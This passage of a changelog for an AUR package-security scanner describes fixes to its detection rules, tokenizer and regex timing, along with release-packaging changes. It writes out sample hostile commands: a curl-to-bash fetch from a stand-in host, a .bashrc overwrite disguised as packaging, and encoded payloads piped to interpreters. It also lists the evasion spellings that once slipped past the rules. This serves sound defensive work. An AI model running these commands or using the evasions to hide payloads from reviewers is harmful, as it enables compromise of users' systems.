  slash to see.

- **The tokenizer now removes an intra-word escape, and X002 stood down in the
  same change.** `c\url` is `curl` to the shell, which drops a backslash before
  an ordinary character. The tokenizer kept it, so the name never
  reconstructed and **no rule saw it at all** - not R001, not anything. It was
  the only bypass found in this pass that reached nothing.

  It was closed in crossfire first, as an `escaped-character` shape, and then
  closed properly in `tokenizer._ESCAPE_REMOVABLE`: every rule that reads a
  command name now sees through it, rather than one rule reporting the
  technique. The shape was retired with it, because a resolved name scored
  there too would be one command scored twice - the same reason `curl""`, which
  always folded, never had a shape. That progression is what this family's
  docstring asks for: it is not a substitute for fixing the tokenizer, and a
  shape retired because the tokenizer caught up is the arrangement working.

  Only the meaningless escapes are removed - a backslash before a letter,
  digit, `_`, `.` or `/`. `\|` is a **literal pipe, not a pipeline**, and
  unescaping it would have built a pipe-to-shell out of `curl x \| sh`, which
  runs nothing of the sort, and handed R001 a false positive. `\ ` holds one
  word together, `\$` is what stops an expansion, `\\` is a literal backslash,
  and an escape inside quotes is left alone so `printf '\x63\x75\x72\x6c'`
  still reaches the ANSI-C decoder. Bash removes every backslash; going that
  far here would not be more faithful, it would invent syntax the line did not
  have.

### Fixed

- **A negated character class was probed with the one character it excludes.**
  `_representatives` read `[^\s]` as if it were `[\s]` and derived `" "`;
  `[^0-9]` derived `"1"`. A pattern probed with input it cannot consume measures
  zero time, and zero is indistinguishable from fast, so **every pattern driven
  by a negated class was scored safe without ever being measured** - the same
  failure that let a quadratic `/+$` ship, surviving in a second form. The
  representative is now asked of the compiled class instead of inferred from its
  text, which answers positive and negated classes by the same mechanism.

- **The tokenizer folds case conversion and array slices.** `${c,,}` on
  `c=CURL` is `curl`; `${a[@]:0:1}` on `a=(curl x)` is `curl`. Neither resolved,
  so the payload rules saw the expansion rather than the command and X002
  reported the *technique* instead - which is the crossfire family's job only
  for as long as the tokenizer cannot do it. Both now reach R001 directly, as
  the escape fix did before them. `${c//X/}` already resolved and needed
  nothing.

- **The line-splitting fix had missed four modules, including the whole
  crossfire family.** The first sweep replaced `name.splitlines()` and could
  not see `clamp_text(diff_text).splitlines()` - a call on a call. So
  `sabotage`, `crossfire`, `adoption` and `buildfetch` kept Python's line
  semantics, and a payload split by `\v` or `U+2028` stayed invisible to the
  sabotage family, every crossfire rule and the orphan-adoption rules. Also
  missed: `analysis/pipeline.py`, where `difflib.unified_diff` **generates**
  the diff from PKGBUILD text, so a `U+2028` in a recipe produced diff lines
  that did not correspond to the file every downstream rule then read.

  All of them go through `tokenizer.split_lines` now, and
  `test_no_matching_module_splits_lines_the_python_way` greps for the rest -
  the defect was that a grep was not general enough, so the fix is a grep that
  is. It found this one: X008 below could not fire on `U+2028` or NEL, and the
  reason was not X008.

- **Every `{0,N}` in a crossfire shape was a bypass for typing N+1
  characters.** Four of them: 40 inside a partial quote, 60 before a
  confusable, 60 inside a brace group, 200 between a decode and its pipe. So
  `c"u"rl` fired and `c"uuu…45…u"rl` did not, on length alone, and the same
  for a padded brace group, a long command word with the confusable late in
  it, and a decode separated from its pipe by 201 characters.

  The bounds existed for backtracking safety, so removing them needed the
  safety back by other means: **possessive quantifiers** (`*+`, Python 3.11+)
  where the class already excludes what follows - `[^\n|;&]*+` cannot swallow
  the `|` it is hunting, so it never backtracks - and a **lookahead** where
  the span must give ground, asserting the separator once instead of
  searching for it from every position.

  That second half was not optional. The naive removal made two shapes
  **quadratic**: 31ms on one clamped line for the brace group and 26ms for
  X001. A bound traded for a quadratic is no trade - `is_superlinear` refuses
  that shape at compile time, and it is the thing this project has spent its
  hardening budget removing. Both are linear now (0.01ms and 1.8ms), pinned
  by `test_an_unbounded_span_stays_linear`.

- **Seven spellings of the same instruction walked past X003 and X004.** Each
  missed for a reason that says nothing about intent:

    - `set +xv` - the pattern wanted the `x` last in the option cluster, so
      `set +vx` fired and `set +xv` did not, on letter order alone.
    - `TERM='dumb'` and `TERM="dumb"` - a quote sets exactly the same
      variable.
    - `exec 2>>/dev/null` and `exec &>/dev/null` - only the truncating
      redirect was listed, and appending detaches a stream as thoroughly.
    - `sh -ce` and `bash -cl` - the `c` may sit anywhere in the cluster, and
      requiring it last let both through. The cluster must still hold two
      letters, which is what keeps an ordinary `sh -c` out.
    - `ash -lc`, `mksh -lc` - X003 carried its own five-shell list while X001
      had just been widened to a dozen. It uses the same list now, minus the
      interpreters, because `python -lc` means nothing.

  Still zero on the locked benign corpus after all of it.

- **A false positive that was not there.** X002 is CRITICAL, so a name the
  tokenizer *can* resolve must never reach it - `export CMD=curl` then `$CMD`
  is an ordinary recipe, and a rule firing CRITICAL on it would be worse than
  the evasion it guards against. Checked across `export`, `declare`, `local`,
  `readonly` and `typeset`: all silent, all resolved. Pinned, because the next
  change to the variable table is what would break it.

- **X005's staging exemption was case-insensitive and applied to the whole
  line.** Both were ways out of a HIGH rule. `$PKGDIR` is not a makepkg
  variable - it expands to nothing - so
  `install -Dm644 x "$PKGDIR/../../home/alice/.bashrc"` wrote into a home
  directory while claiming to be packaging, bought for the price of a shift
  key. And because the exemption was tested against the whole body, a real
  `$pkgdir` anywhere on the line bought silence:
  `echo "$pkgdir" && cp payload /home/alice/.bashrc` reported nothing.

  The exemption is case-sensitive now and belongs to the **target**: what
  makes a write packaging is that the path being written is under a staging
  root, which is a property of one word rather than of the line. Genuine
  staged writes stay exempt.

- **A URL scheme is case-insensitive, and two crossfire shapes were not.**
  `HTTPS://1.2.3.4/p.tar.gz` walked past X006's raw-IP shape and
  `HTTP://0x7f000001/` past X003's encoded host, both for a shift key. The
  shortener shape sitting beside them was already case-insensitive, which is
  what makes this an accident rather than a decision.

- **X001's executor list failed the way lists fail.** It read
  `sh|bash|zsh|dash|ksh`. `ash`, `mksh`, `pdksh`, `yash`, `posh`,
  `busybox sh`, `busybox ash`, `env -S sh`, `env -i bash`, `command -p sh`,
  `source /dev/stdin` and `. /dev/stdin` each took the decoded payload and
  ran it while the rule said nothing - twelve spellings, one of which R001
  already knew about, which is the tell that this was an oversight and not a
  boundary.

  Interpreters are now included too: `printf '\x63...' | python3` decodes an
  encoding and executes it, which is X001's whole claim, and the escape blob
  is what makes it unambiguous - no recipe pipes a hex blob into an
  interpreter by accident. The rule is renamed from *Encoded Payload Decoded
  To A Shell* to *Encoded Payload Decoded And Executed* so the name says what
  it does. Still **zero** on the locked benign corpus after the widening.

- **X008, whitespace a shell does not split on.** bash splits words on space,
  tab and newline. Python's `\s` also matches NBSP, NNBSP, the ogham and
  ideographic spaces, NEL and the line and paragraph separators - so a line
  reading `make install` with a NBSP between the words **displays as a command
  and executes as one unknown word**. What the reviewer reads is not what the
  shell runs.

  R013 is FATAL and claims bidi overrides, zero-width characters and tag
  characters. It does not claim these, so nothing scored them and nothing
  reported them - and a payload rule that spells whitespace as `\s` fires
  *around* one: R001 reported "curl piped to bash" for a line that runs no
  curl, which describes the wrong thing rather than nothing.

  MEDIUM, not FATAL: the line fails closed - the command is simply not found -
  and the realistic benign cause is a command copy-pasted from a web page.
  Measured before weighted, as the family requires: **zero** hits on the locked
  benign corpus. One diff in 3,246 carries such a character at all, in the text
  of a font licence, which is not a shell file and never reaches the file gate.
  The family's documented reason for having no X008 was that R013 left it
  nothing to do; that is true of R013's codepoints and not of these, so the
  reasoning is corrected rather than quietly dropped.

- **A shared command-position prefix was quadratic in newlines.** `_CMD` -
  the "start of subject, or just after a separator" prefix that a dozen
  sabotage rules and two crossfire rules are built from - ended in `\s*`,
  which matches a newline. On a subject holding many of them the engine
  re-scanned a run of newlines from every position: 8,192 cost **2.4s** in
  `_SHRED_HOME_RE` and **5.8s** in `_HISTORY_WIPE_RE`.

  Nothing reaches it today: every caller matches one line at a time and a
  line holds no newline, so this was latent rather than live. It is still
  the shape [A14](security-design/security-model.md) exists to forbid, sitting in a prefix a
  dozen rules share, and it stayed invisible for as long as it did because
  the probe alphabet could not produce a newline - which is the argument for
  fixing an alphabet before trusting any timing taken with it. The prefix is
  horizontal-only now (2.4s -> 1ms, 5.8s -> 4.7ms) and matches the same text:
  a command word follows spaces or tabs on its own line, and the newline
  boundary is the lookbehind's job.

- **Four code-emitted rules fired on an escaped pipe.** The TOML audit only
  reads `rules.toml`, so the R001-R003/R045 fix never reached the rules
  defined in source: `build._REMOTE_XARGS_SHELL_RE`,
  `delivery._PIPE_TO_SHELL_RE`, `network._PIPE_TO_SHELL_RE` and crossfire's
  own `X001_RE` all matched the inert spelling. All four now require an
  unescaped pipe. The audit that found them reads every `re.compile` in the
  source - 232 patterns against the 31 in the TOML set.

- **A class of control escapes derived no probe alphabet.**
  `[\t\n\r\f\v]+` was timed against input it cannot consume, because the
  scan for literals saw `t`, `n`, `r` - the letters, not the controls they
  name. Single-letter escapes are decoded now, which is what surfaced the
  `_CMD` quadratic above.

- **Three more rules fired on an escaped pipe.** R001 was the loudest but not
  the only one: R002 (wget to shell), R003 (base64 decode into a pipe) and R045
  (binary encoding pipe) all matched the inert spelling too, because each
  describes a *pipeline* and none of them checked that the bar was operative.
  All four now require an unescaped pipe, all four superseded spellings are
  registered for `config sync-rules --update`, and the corpus replay is
  identical on both sides of the change: zero-rate 68.4%, flag rate 11.9%,
  benign p95 35, CRITICAL p5 60. A strict narrowing that costs no recall is
  what removing a false positive should look like.

- **A FATAL rule's cost had never actually been measured.** R013's class is
  `\u202A-\u202E` and friends, and every fixed probe in `regex_safety` is
  ASCII, so both its backtracking risk and its growth ratio were taken against
  input it cannot match - and a measurement with the wrong alphabet reports
  zero, which reads exactly like fast. When no ASCII candidate fits a class,
  the probe character now comes out of the class body itself. R013 measures
  against `U+202A` and `U+200B` now, and is genuinely cheap; the point is that
  the check says so on evidence rather than by accident.

- **The rule linter had the same load sensitivity as the audit.** It measures
  backtracking by running the pattern, so a clean ruleset linted as unlinted
  depending on what else was on the machine - `test_shipped_default_rules_are_clean`
  passed alone and failed inside the full suite. Same fix as the audit and the
  bounded-matching gate: re-measure and keep the minimum. A checker that fails
  for reasons unrelated to what it checks teaches operators to ignore it.

- **R001 fired on an escaped pipe.** `curl x \| sh` passes a literal bar to
  curl as an argument and starts no pipeline; the rule matched it anyway - a
  false positive on the highest-severity, highest-recall rule in the set. The
  pattern now requires the pipe to be unescaped, which is exactly why the
  tokenizer keeps `\|` intact. Verified against the full corpus replay: benign
  rates and labelled-fixture recall both unchanged. The superseded pattern is
  registered so `config sync-rules --update` repairs an existing install.

- **Three JSON body keys were unreachable on `Report`.** `required_by`,
  `ioc_matches` and `scan_truncated` were all in `to_dict()` and absent from the
  object, so a caller wanting an indicator hit had to serialise the report to
  read a field the report already held. All three are attributes now, and
  `test_every_json_body_key_is_reachable_on_the_report` closes the class rather
  than the three instances.

- **Two timing checks failed under load and passed alone.** The regex audit and
  the bounded-matching gate both compared a wall-clock measurement against a
  fixed budget, so contention alone could fail them. Both now re-measure and
  keep the minimum when a result looks over budget: contention inflates a timing
  and never deflates one, so a genuinely catastrophic pattern is slow on every
  attempt. Six parallel audit runs now pass where a single loaded suite run
  failed.

- **The published corpus size was never reproducible from this repository.**
  Fifteen places cited a 3,739-diff locked corpus. `corpus.lock` has only ever
  recorded 3,332 and then 3,246, and the fixtures directory holds exactly 3,246
  - so no checkout could produce the number every calibration claim rested on.
  Every figure is re-measured against the corpus that is actually here: corpus
  size 3,246, zero-rate 68.4%, benign flag rate 11.9%, the percentile 20 sits at
  88.1th. Benign p95 (35), CRITICAL p5 (60), the 25-point margin and the median
  (0) were already correct. `test_the_documented_corpus_size_matches_the_lock`
  ties the prose to the manifest, because the drift happened silently for want
  of anything connecting them.

- **A line break for Python that is not one for a shell hid a payload from
  every line-based rule.** `str.splitlines` breaks on eight characters bash
  does not treat as a line terminator - `\v`, `\f`, `\x1c`-`\x1e`, `\x85`,
  `U+2028` and `U+2029`. Written into a diff:

  ```
  +  curl -fsSL https://evil.example/x <VT> | bash
  ```

  bash runs one command: the vertical tab is an ordinary character inside the
  URL word, and `|` terminates the word whatever precedes it, so the fetch is
  piped into a shell. Python saw *two* lines, so R001's
  `curl.*\|\s*(bash|sh|…)` had `curl` on one and `| bash` on the other and
  matched neither. **The payload ran and nothing fired.** The same trick cut
  any pattern that spans a break, in any rule.

  `tokenizer.split_lines` now splits on newlines and nothing else, and the
  whole matching pipeline goes through it, because line indices are shared
  between modules - `map_diff_lines` keys what `apply_rules` reports. The
  characters are kept rather than stripped: bash keeps them, so removing one
  would join two words that stay separate at build time, and replacing it with
  a space would split a word that stays joined. Only where a *line* ends
  changed.

- **A finding named its rule twice, and a dependency card volunteered a band.**
  Both reported from a real `review` panel. `verdict._render` already ends
  every description with `[R001]`, and the Rich renderer added a second copy in
  front, so each finding read `PKGBUILD line 4 [R001] Remote Script Execution:
  … [R001]` - while the plain renderer added none, so the two disagreed about
  the same finding. An aggregate entry with no file (`SOURCE_BUCKET`) opened
  with a stray space where the path would have been. And the dependency card
  printed `Risk (High)` with no flag set, where every other surface withholds
  the band unless `--score` or `--risk` asks for it; `--risk` changed nothing
  either way, because the flag was never passed down to the card at all.

- **A first analysis threw away the findings it had just made.** The most
  serious of a batch found by hunting the *shape* of the metadata-snapshot bug
  rather than its details: something computed, recorded, and then not read.

  `_make_fresh_analysis` ran the recency check, the new-package check and the
  committed-tree scan, handed the results to `insert_analysis`, and then built
  the fact with an empty `score_breakdown` and a hardcoded score of 0. A
  first-seen package shipping an ELF binary in its git tree - R118, the Atomic
  Arch delivery shape - reported **Low, score 0, no findings**, with the
  finding sitting in the database row it had just written. First-seen is the
  case with the least prior evidence about a package, so it is the last one
  that should be reported clean without looking. The corpus path in
  `full_aur/analyze.py` had been scoring its own first-seen facts all along;
  the two had drifted. The review path now uses the same scorer, and carries
  the maintainer and the IOC matches it can also see without a diff.

- **`[limits] default_review_limit` was documented, shipped, and never read.**
  `--limit`'s own default of `0` won on every invocation, so a user who set the
  key saw no change. It is honoured now, and the shipped value moves from `20`
  to `0`: a review that stops early has not looked at the rest, and narrowing
  what an existing install covers is the wrong direction for the default. An
  explicit `--limit 0` still means all of them and beats the config.

- **A truncated review reported the truncation as a smaller problem.** With
  `--limit 5` against 40 outdated packages the summary read "5 package(s)
  needing update and reviewed": the count of packages *needing* an update was
  silently replaced by the count the limit let through, so the number was wrong
  in the direction that reads as reassuring, and the 35 skipped were never
  mentioned. The summary now names them.

- **Two sections existed only on the Rich renderer.** `inspect` without Rich
  showed no *Resolved commands* section at all - the reconstructed command text
  behind a finding, the deobfuscated `curl` a rule matched on - and no
  maintainer or line counts. `review --verbose` handed off to the full inspect
  panel on the Rich path and returned the same summary on the plain one, so
  asking for detail got you detail only if Rich happened to be installed. Both
  renderers now carry the same sections, and `tests/test_output_parity.py`
  compares them against each other rather than only against the JSON body,
  which is what let the gap sit there: the fixture never populated
  `execution_changes`, and a renderer exercised with an empty section is not
  exercised.

- **The AUR-side version dropped the declared `epoch` and `pkgrel`.** Reported
  by the maintainer of `oolite-git`, whose recipe declares `epoch=1`,
  `pkgver=1.93.1.r7966.7ccbff5e` and `pkgrel=2`, against an install of
  `1:1.93.1.r7967.caea422f-2`. `inspect` rendered the right-hand side as
  `1.93.1.r7966.7ccbff5e`, because `get_pkgver_from_head` matched `^pkgver=`
  and nothing else. The two sides of that line were not the same kind of
  object.

  It was not only display. `compare_installed_to_aur` compares epochs first
  and parses an absent one as zero, so a **non-VCS** package declaring
  `epoch=1` compared 1 against 0 and came out as *installed ahead*: a real
  update reported as a backwards move. `oolite-git` never reached that branch
  only because the VCS short-circuit fires first.

    - `full_version_from_pkgbuild` assembles `[epoch:]pkgver[-pkgrel]` from
      the recipe's own fields. A component that is not literal - `pkgver=$_ver`
      - is omitted rather than guessed at, and no literal `pkgver=` at all
      returns nothing, leaving the existing fallbacks in charge.
    - With both sides full, they are compared as full versions, pkgrel
      included, which is what pacman and every AUR helper do. An AUR `pkgrel`
      bump is now the update it always was; it used to render as "no change"
      even though discovery had just listed the package as outdated on
      exactly that difference. A side that declares no pkgrel still compares
      by epoch and pkgver alone - a pkgrel that was never declared cannot be
      a difference.

- **"Not comparable" never said why, so the reporter reasonably blamed the
  epoch.** `oolite-git` is inconclusive because it computes its version in
  `pkgver()`, which is a deliberate refusal: the AUR text records whatever
  the maintainer's last build produced, so it is stale by design rather than
  predictive. That reasoning was in the source and not in the output. The
  version line now names the cause, and distinguishes it from the other case
  the same constant covers - a version that could not be read at all -
  without adding a field to the report body.

- **A first analysis still drew the backwards arrow.** The reporter's first
  `inspect` printed `1:1.93.1.r7967.caea422f-2 -> 1.93.1.r7966.7ccbff5e` and
  the second, with a prior analysis on record, printed "not comparable":
  whether a downgrade was drawn as an update depended on how many times the
  package had been inspected. `_make_fresh_analysis` never set
  `version_comparison`. The suppression added in 0.12.0 had landed on the
  incremental path only.

- **The inspect panel printed `First analysis.[]` and said Status twice.**
  `[]` is not a Rich close tag, so it rendered literally and the style never
  closed; the same row duplicated the Status line the foot of the panel emits
  unconditionally.

- **A quadratic pattern was scored safe because its alphabet was punctuation.**
  `_representatives` harvested escapes, character classes and the first
  *alphanumeric* literal, so `/+$` derived no alphabet at all, `growth_ratio`
  fell back to probing with `a` - which `/` can never match - and both
  measurements came back at zero. Zero is below the noise floor, the growth
  check was skipped, and a skipped measurement scored the same as a fast one.
  The module's docstring had already named this class of failure: "a fixed
  probe list is the attacks somebody thought of, and the classes it omits
  score zero rather than unknown". The `or ["a"]` fallback was the same trap
  one level down, unguarded.

    - Literals are now harvested whatever their character class, with the
      pattern's *syntax* - a `:` from `(?:`, a digit from `{1,64}`, a class
      body - stripped first, since probing with syntax is the same wrong
      alphabet in a different costume.
    - The fallback for a pattern whose alphabet cannot be derived is several
      characters wide, and says in place that unmeasured is unknown, not safe.
    - The widened detector immediately caught a **shipped** rule: R007's
      `\+.*\.install.*` is quadratic. It is now `^\+.*\.install`, matching
      exactly the same text on an added line, where the diff marker is at
      position 0. An installation written before this release still holds the
      old pattern and, because a refused pattern stops matching *silently*,
      would lose the rule: the superseded pattern is registered so
      `trustsight config sync-rules --update` repairs it, `trustsight lint`
      reports it as an ERROR, and the refusal log now names the pattern.

- **`review` compared against a metadata snapshot it never refreshed, so a
  machine with pending AUR updates was told it had none.** Reported from a
  0.13.1 install where `trustsight review` printed "No outdated packages
  found" while `yay -Syu` listed four AUR updates on the same system. The
  snapshot was downloaded on first run and reused unconditionally from then
  on: `load_metadata` recorded `snapshot_time` and no caller ever read it,
  and the only code path that refetches the dump is the corpus builder, which
  a `review`-only user never runs. So this was not an edge case, it was every
  installation's steady state after the first day.

  The failure mode is what makes it severe rather than merely wrong. A stale
  snapshot does not produce an error or an empty result: every installed
  package resolves to the version the snapshot recorded, `vercmp` says they
  are equal, and the tool answers "nothing to review" in green. The one
  output a security tool must never produce quietly is *all clear* when it
  has not looked.

    - The snapshot is now refetched once it is older than
      `[discovery] metadata_ttl_minutes` (default 60, matching the RPC path's
      `cache_ttl_minutes`), and `load_snapshot` returns the timestamp
      alongside the packages so the age cannot be dropped on the floor again.
    - A snapshot with no recorded timestamp counts as stale, so an existing
      install self-heals on its next review rather than needing the file
      deleted by hand.
    - A refresh that fails keeps the snapshot on disk and **warns**, naming
      its age and saying a package updated since then will not be reported.
      Falling back to "no outdated packages" on a network failure would
      reproduce the original bug at the moment the user is least able to
      notice it. An empty dump is refused for the same reason: it would
      overwrite a working snapshot with nothing.
    - `metadata_ttl_minutes = 0` restores the old behaviour for an offline
      machine that must pin the snapshot it has.

- **The AUR PKGBUILD advertised v0.13.1 with v0.13.0's checksum.** Reported
  by a user, and accurate: the recorded `f083582...` is the v0.13.0 tarball,
  while v0.13.1 hashes to `6c19cea4...`. The checksum was written by a second
  commit *after* the tag, because GitHub's on-demand archive cannot exist
  until the tag does, so every release passed through a window where the
  branch was inconsistent. For v0.13.1 the workflow that closes that window
  failed and the window never closed. Contributing cause: `check()` run from
  the release tarball failed three tests, one of which was a direct
  contradiction between `.gitattributes export-ignore` (which removes
  `packaging/` from the archive) and the `critical paths are synchronised`
  gate (which required `packaging/aur/PKGBUILD` to exist).

### Changed

- **The source is a release asset built by this repository, not GitHub's
  generated archive.** `scripts/build_release_tarball.py` produces the
  tarball deterministically: mtimes, uid/gid and member order normalised,
  gzip given no timestamp, output a pure function of the paths and contents
  `git archive` selects. Because `packaging/` is export-ignored, recording
  the checksum in the PKGBUILD cannot change the tarball it describes, so the
  checksum ships in the same commit as the version bump and no repair step
  exists to fail. Release assets are immutable, which also closes the
  long-standing exposure to GitHub regenerating archives and invalidating
  recorded checksums, as it did ecosystem-wide in 2023.

- **`release-pkgbuild.yml` verifies instead of repairing.** It no longer
  computes a checksum or commits to the default branch. On a published
  release it rebuilds the tarball from the tag, asserts the PKGBUILD already
  records that checksum, asserts the published asset is those exact bytes,
  and then builds and installs it with `check()` enabled.

- **The critical-path existence check tolerates the archive.**
  `ARCHIVE_EXCLUDED_PATHS` in `scripts/critical_paths.py` names the paths
  `export-ignore` legitimately removes; the gate skips their existence check
  when running from an extracted tarball and enforces it everywhere else.
  `test_packaging_is_export_ignore_from_archives` skips when there is no git
  checkout to archive rather than failing on `dubious ownership`.

### Stats

- 6 commits since v0.13.1
- 2599 tests (57 files), all passing
- 65/65 security gates, 10/10 calibration gates
- Package version 0.13.2

## [0.13.1] - 2026-08-12

### Fixed

- **The PKGBUILD workflow failed twice on every release.** A release moves
  `pkgver` and the recorded checksum in two separate commits, and it cannot
  do otherwise: the checksum is of the tarball GitHub builds from the tag, so
  it is unknowable until the tag exists. `pkgbuild.yml` runs on every push,
  including the version-bump commit and the tag pointing at it, and asserted
  that the recorded checksum matches the tarball for the recorded version.
  Between those two commits that assertion cannot hold, so the job failed for
  a state the release procedure guarantees, once for the branch push and once
  for the tag push. The workflow now identifies the window (the tag for
  `pkgver` does not exist yet, or `HEAD` is the tag's own commit) and skips
  the tarball steps with a notice. Outside the window the assertion is
  unchanged and just as strict.

- **`check()` never ran against the release tarball it was added to
  protect.** v0.12.1 added a build of the shipped artifact so a regression
  that breaks it fails CI instead of reaching users, but that build lives in
  `pkgbuild.yml` and could not see the release it was meant to guard. The
  only commit where the checksum assertion can pass is the
  `packaging: set checksum for vX` commit, which `release-pkgbuild.yml`
  pushes with `GITHUB_TOKEN`, and GitHub does not trigger workflows from such
  pushes. The guarantee therefore first held on the next unrelated push, well
  after users could install the release. `release-pkgbuild.yml` now builds
  and installs the tarball itself (`makepkg -si --noconfirm`, no `--nocheck`)
  in the job that already has the container, the tarball and the corrected
  PKGBUILD, so the release run proves the artifact before publishing it.

### Stats

- 4 commits since v0.13.0
- 6 files changed, +106 / -6
- 2029 tests (47 files), all passing
- 51/51 security gates, 10/10 calibration gates
- Package version 0.13.1

## [0.13.0] - 2026-08-12

### Added

- **A public API (`trustsight.api`).** Every flow the CLI drives is available
  as a library: `TrustSight` exposes `inspect`, `analyze_text`, `review`,
  `refresh_corpus`, `watch`, `pivot`, `history`, `packages`, `forget`,
  `prune`, `config` and `status`, returning frozen dataclasses (`Report`,
  `ReviewResult`, `Finding`, `HistoryEntry`, `TrackedPackage`, `CycleReport`,
  `PivotResult`, ...) whose `to_dict()` is byte-identical to the
  corresponding `--json` output. The `trustsight` package resolves these
  names lazily (PEP 562), so `import trustsight` for `__version__` alone
  never loads typer, rich or the analysis stack. The CLI and the API share
  one pipeline: the review engine moved out of `cli/review.py` into
  `trustsight.review`, and `cli/review.py` keeps its historical spellings as
  re-exports. `review --json` during a metadata bootstrap now reports
  `{"status": "metadata_downloaded", ...}` and stays a pure JSON document.
  See [python-api.md](reference/python-api.md).

- **Shared CLI/API evaluation semantics.** The public API and CLI now consume one reporting layer for findings, verdicts, risk bands, coverage, changes, suppressions and JSON serialization. API limits, explicit package lists and watch parameters are validated before analysis begins, and API results are returned as dataclasses without rendering terminal output.

- **Public API inputs are bounded before side effects.** Package and indicator names, repository and package lists, PKGBUILD text, metadata text, and history/review limits now have explicit ceilings with type and boolean validation.

- **Adversarial security coverage.** Deterministic tokenizer fuzzing, regex audits, differ hostile-input checks, archive hardening tests and critical path policy tests are now part of the test and security-gate coverage.

- **A rule taxonomy (`RuleCategory`).** `src/trustsight/categories.py` gives
  every documented rule exactly one category naming the kind of claim it
  makes: `fetch-and-execution`, `obfuscation`, `deception`,
  `install-and-persist`, `staging-and-recon`, `integrity`,
  `naming-and-dependency`, `maintainer-and-metadata`, `temporal`,
  `composition`, `count-based`, `corpus-behavioral`, and `crossfire`
  (reserved, no rules). This is a different axis from the per-rule
  `category` field, which names the capability a match touched and is what
  R072 counts; nothing about findings, scoring or the report payload
  changes. `RULE_CATEGORIES` maps all 128 documented sections,
  `category_of()` and `rules_in()` read it, and `tests/test_docs.py` fails
  if a rule is uncategorised, documented on a page its category does not
  own, or missing from the index.

### Changed

- **The rules reference is one page per category.** `reference/rules.md`
  became `reference/rules/`, with [an index](rules/index.md)
  carrying the type legend and a quick-reference table for all 128 rules,
  one page per `RuleCategory`, and
  [`system.md`](reference/rules/system.md) holding everything that is not an
  individual rule definition: the `rules.toml` field table, the severity
  weights, the FATAL short-circuit, the measured fire rates, the Class A to
  E taxonomy, the C-series and D-series sections, and the reserved
  identifier ranges. Every meta anchor (`#c-series`, `#d-series`,
  `#fatal-rules`, `#class-d-rules`, `#experimental-fire-rates`,
  `#not-rules`, ...) keeps its spelling on `system.md`, which also keeps a
  stub anchor for every rule id pointing at the page that now defines it, so
  no `#rXXX` link breaks. The index's legend and table are generated by
  `scripts/build_rules_index.py`. Rule text is unchanged.

- **Differ input is bounded and deterministic.** Generated patches, companion files, paths, and extracted URL tokens now have explicit limits; companion blobs are checked before reading, malformed hunks fail closed, and URL/file summaries use stable ordering. Adversarial differ tests and security gates cover hostile size, malformed syntax, and repeatability.

- **Diff truncation is UTF-8-safe and shared across analysis paths.** Git and offline analysis use the same bounded prefix helper and preserve an explicit truncation flag, so partial multibyte input cannot corrupt parser text and truncated results remain covered by `diff_truncated`.

- **The rules reference documents every implemented rule.** Added sections
  for R132 (Indirect Command Expansion), R136-R140 (Committed File Executed
  Without Declaration, Fetch Then Execute, Downloaded Source File Executed,
  Service ExecStart Targets Undeclared Binary, PATH Injection With Undeclared
  Directory) and a Declared-practice findings subsection for P001-P007; the
  delivery section header and Tier A span now cover R001-R140.

- **Tokenizer hostile-input coverage was expanded.** A deterministic fuzz harness now exercises assignments, nested and cyclic expansion, malformed quoting, arrays, namerefs, command substitutions, diff markers, Unicode, memoization and the `scan_diff` boundary. It asserts bounded output, termination, deterministic results and JSON-safe integration output without changing the deliberately open R133-R135 behavior.

- **Regex backtracking remains bounded by input clamping.** Rule matching still uses Python's standard `re` module; every logical line is clamped to 8 KiB before matching and the security gates measure hostile matching time. A staged regex hardening plan is documented in the security model rather than adding a new runtime dependency without comparative evidence.

- **Configured regexes now fail closed at runtime.** A pattern that exceeds the bounded adversarial probe budget is refused by the rule compiler instead of being run against package-controlled text. `scripts/regex_audit.py` audits configured and source patterns, and `scripts/benchmark_regex_engines.py` provides an optional comparison with the third-party `regex` engine without adding it as a runtime dependency.

- **CI actions are pinned to immutable commit SHAs.** GitHub workflow actions no longer follow mutable version tags, and the signed-commit workflow shares one canonical critical-path list with the security policy and contributor guidance.

- **Seed archive handling is stricter.** Seed imports now cap archive member counts and refuse symlinks, hardlinks, device nodes and FIFOs before extraction, preserving the existing size and path-containment limits.

- **Documentation and default-report language were aligned with the security model.** The README now describes deterministic evidence reports rather than risk-score verdicts, documents the opt-in `--score`/`--risk` display, removes the obsolete LLM wording, and points at the published documentation site.

### Stats

- 19 commits since v0.12.1
- 84 files changed, +8112 / -2415
- 2029 tests (47 files), all passing
- 51/51 security gates, 10/10 calibration gates
- Package version 0.13.0

## [0.12.1] - 2026-08-11

### Changed

- **The release tarball's checksum is validated end to end in CI.** The Arch
  containers install git before checkout, so `actions/checkout` performs a
  real clone instead of falling back to the source archive (which honours
  `.gitattributes` `export-ignore` and therefore omits `packaging/`). The
  `PKGBUILD` workflow downloads the actual shipped tarball, fails the build
  with an explicit error on a checksum mismatch, and builds from it with
  `makepkg`; no `--skipchecksums` anywhere. The release workflow computes the
  checksum from the served tarball, verifies it with
  `makepkg --verifysource`, and commits the PKGBUILD and `.SRCINFO` to the
  default branch; the tag stays frozen so the tarball, and therefore the
  checksum, stays stable.
- **The PKGBUILD CI job now executes `check()` against the release tarball.**
  The build step dropped `--nocheck`, so a regression that breaks the shipped
  artifact fails the `PKGBUILD` workflow instead of reaching users.
- **Calibration figures refreshed to the 3,246-diff locked corpus.** The
  published numbers now match the committed corpus: 69.1% benign zero-rate,
  benign p95 = 45 against malicious p5 = 60, strict positive separation as
  the only separation gate. The stale 3322-diff references and pre-B10
  numbers across [security.md](security-design/security-model.md), the reading-a-report guide,
  fire-rates, the benchmarks page and the index pages were reconciled, and
  the CONTRIBUTING quick start now runs the security gates.
- **The README was modernized** to match the current CLI surface and the
  signed release channel, with verified links across the documentation.

### Added

- **R122: the corpus path reports archive trailer anomalies.** The snapshot
  tarball bytes fetched for the full-AUR corpus now go through
  `check_archive_trailer`, a pure function over bytes: trailing bytes after
  the gzip member, a missing tar end-of-archive block, or content after the
  zip end-of-central-directory record produce a stamped R122 finding,
  surfaced exactly like the R118-tree scan results. The review path still
  never downloads PKGBUILD-declared URLs, so R122 only ever sees the AUR's
  own snapshot tarballs; see [rules.md](rules/integrity.md#h070).
- **The malicious corpus is committed source.** All 164 malicious `.diff`
  bodies are now committed (a gitignore override for
  `tests/fixtures/malicious/`), so a fresh clone runs the recall and
  separation gates on the full corpus with no generator step.
  `scripts/verify_fixtures.py` checks every `expected.json` record against
  its `.diff` (no missing bodies, no orphans, per-category counts), and a new
  `fixture-determinism` job regenerates all five generators on a fresh
  checkout and fails if the tree drifts from the committed record.
